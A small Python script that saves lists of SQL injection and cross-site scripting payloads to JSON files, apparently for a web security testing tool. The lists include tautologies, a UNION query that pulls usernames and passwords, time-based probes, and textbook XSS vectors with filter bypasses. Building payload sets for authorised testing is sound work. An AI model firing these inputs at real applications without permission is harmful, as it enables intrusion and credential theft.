import json
import os

sqli = [
  { "payload": "1' OR 1=1#", "description": "Classic tautology with hash comment" },
  { "payload": "1' OR '1'='1", "description": "String tautology" },
  { "payload": "1' UNION SELECT user, password FROM users#", "description": "Union-based data extraction" },
  { "payload": "1' AND SLEEP(5)#", "description": "Time-based blind probe" },
  { "payload": "1' AND 1=1#", "description": "Boolean TRUE probe" },
  { "payload": "1' AND 1=2#", "description": "Boolean FALSE probe" }
]

xss = [
  { "payload": "<script>alert('XSS')</script>", "description": "Basic script tag" },
  { "payload": "<img src=x onerror=alert('XSS')>", "description": "Image onerror" },
  { "payload": "<svg onload=alert('XSS')>", "description": "SVG onload" },
  { "payload": "javascript:alert('XSS')", "description": "JavaScript URI" },
  { "payload": "\"><script>alert('XSS')</script>", "description": "Attribute escape" },
  { "payload": "'><script>alert('XSS')</script>", "description": "Single-quote attribute escape" },
  { "payload": "<body onload=alert('XSS')>", "description": "Body onload" },
  { "payload": "<iframe src=javascript:alert('XSS')>", "description": "iframe JS URI" },
  { "payload": "<ScRiPt>alert('XSS')</ScRiPt>", "description": "Mixed-case bypass" },
  { "payload": "&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;", "description": "HTML entity encoded" }
]

os.makedirs('payloads', exist_ok=True)
with open('payloads/sqli.json', 'w') as f:
    json.dump(sqli, f, indent=2)
with open('payloads/xss.json', 'w') as f:
    json.dump(xss, f, indent=2)

print("Payload files fixed and saved correctly!")